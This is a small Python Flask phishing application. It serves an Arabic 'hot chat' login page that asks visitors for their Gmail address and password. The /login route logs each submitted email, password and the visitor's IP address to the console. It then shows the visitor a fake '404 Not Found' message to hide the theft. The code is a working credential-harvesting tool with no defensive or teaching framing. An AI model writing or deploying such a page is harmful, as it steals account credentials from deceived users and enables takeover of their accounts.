from flask import Flask, render_template_string, request

app = Flask(__name__)

html_template = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>دردشة ساخنة</title>
    <style>
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background-image: url('/static/m');
            background-size: cover;
            background-position: center;
            background-repeat: no-repeat;
            background-attachment: fixed;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
        }
        .login-card {
            background: rgba(255, 255, 255, 0.95);
            padding: 40px;
            border-radius: 12px;
            box-shadow: 0 10px 25px rgba(0,0,0,0.3);
            width: 100%;
            max-width: 350px;
            box-sizing: border-box;
        }
        input {
            width: 100%;
            padding: 15px;
            margin: 12px 0;
            border: 1px solid #ccc;
            border-radius: 6px;
            box-sizing: border-box;
            font-size: 16px;
        }
        button {
            background-color: #28a745;
            color: white;
            padding: 15px;
            border: none;
            border-radius: 6px;
            width: 100%;
            cursor: pointer;
            font-size: 18px;
            font-weight: bold;
        }
        button:hover {
            background-color: #218838;
        }
        h2 {
            text-align: center;
            color: #ff0000;
            margin-bottom: 25px;
        }
    </style>
</head>
<body>
    <div class="login-card">
        <h2>دردشة ساخنة</h2>

        <form method="POST" action="/login">
            <input type="email" name="email"
                   placeholder="أدخل بريد Gmail" required>

            <input type="password" name="password"
                   placeholder="كلمة المرور" required>

            <button type="submit">دخول</button>
        </form>
    </div>
</body>
</html>
"""

@app.route('/')
def home():
    return render_template_string(html_template)

@app.route('/login', methods=['POST'])
def login():
    email = request.form.get('email')
    password = request.form.get('password')

    client_ip = request.remote_addr

    print(f"\n[+] محاولة دخول من: {client_ip} | البريد: {email} | كلمة المرور: {password}", flush=True)

    return "<h3>404 Not Found</h3>"


if __name__ == '__main__':
    app.run(host='0.0.0.0', port=3000)
